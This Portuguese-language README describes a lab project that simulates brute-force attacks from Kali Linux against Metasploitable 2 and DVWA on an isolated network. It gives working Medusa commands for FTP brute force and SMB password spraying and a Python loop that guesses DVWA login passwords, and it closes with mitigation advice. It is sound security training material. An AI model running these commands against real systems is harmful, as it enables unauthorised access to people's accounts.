# 🔐 Projeto Prático: Simulação de Ataques de Força Bruta com Kali Linux e Medusa

## 📌 Objetivo
Este projeto tem como objetivo simular cenários de ataque de força bruta utilizando a ferramenta Medusa em ambientes vulneráveis (Metasploitable 2 e DVWA), com foco em aprendizado prático e medidas de mitigação.

---

## 🖥️ Estrutura do Ambiente

| Máquina         | Sistema Operacional | IP (exemplo)     | Função                      |
|----------------|---------------------|------------------|-----------------------------|
| Kali Linux      | Kali Rolling        | 192.168.56.102   | Máquina atacante            |
| Metasploitable 2| Ubuntu 8.04         | 192.168.56.101   | Máquina vulnerável          |

- Rede: Host-only (VirtualBox)
- Comunicação testada via `ping`

---

## 🧪 Cenários de Ataque

### 1. Ataque de Força Bruta em FTP

**Comando:**
```bash
medusa -h 192.168.56.101 -u msfadmin -P wordlists/passwords.txt -M ftp -n 21 -f -v
```

**Resultado esperado:**
- Acesso ao serviço FTP com credenciais fracas.

---

### 2. Automação de Ataque em Formulário Web (DVWA)

**Script Python:**
```python
import requests

url = "http://192.168.56.101/dvwa/login.php"
for pwd in open("wordlists/passwords.txt"):
    r = requests.post(url, data={"username":"admin", "password":pwd.strip()})
    if "Login failed" not in r.text:
        print(f"Senha encontrada: {pwd}")
        break
```

**Pré-requisitos:**
- DVWA configurado em modo "Low Security"
- Burp Suite pode ser usado para interceptar e entender o fluxo de autenticação

---

### 3. Password Spraying em SMB

**Comando:**
```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -p 123456 -M smbnt -n 445 -f -v
```

**Resultado esperado:**
- Identificação de usuários com senhas fracas compartilhadas

---

## 📁 Wordlists Utilizadas

- `users.txt`: lista de usuários comuns (`admin`, `guest`, `msfadmin`, etc.)
- `passwords.txt`: senhas fracas (`123456`, `password`, `admin`, etc.)

---

## ✅ Validação de Acessos

- FTP: acesso confirmado via `ftp` no terminal
- DVWA: login bem-sucedido redireciona para dashboard
- SMB: acesso pode ser validado com `smbclient` ou `enum4linux`

---

## 🛡️ Recomendações de Mitigação

| Serviço | Mitigação |
|--------|-----------|
| FTP    | Desativar serviço, usar SFTP, autenticação forte |
| DVWA   | Implementar CAPTCHA, limitar tentativas, MFA |
| SMB    | Políticas de senha forte, bloqueio após tentativas, monitoramento de logs |

---

## 📸 Evidências

- Capturas de tela dos acessos bem-sucedidos
- Logs dos comandos utilizados
- Resultados salvos em `results/`

---

## 🧠 Reflexões

- Medusa é poderosa, mas exige conhecimento dos serviços e usuários
- DVWA é excelente para entender vulnerabilidades web
- Password spraying é mais furtivo que força bruta tradicional


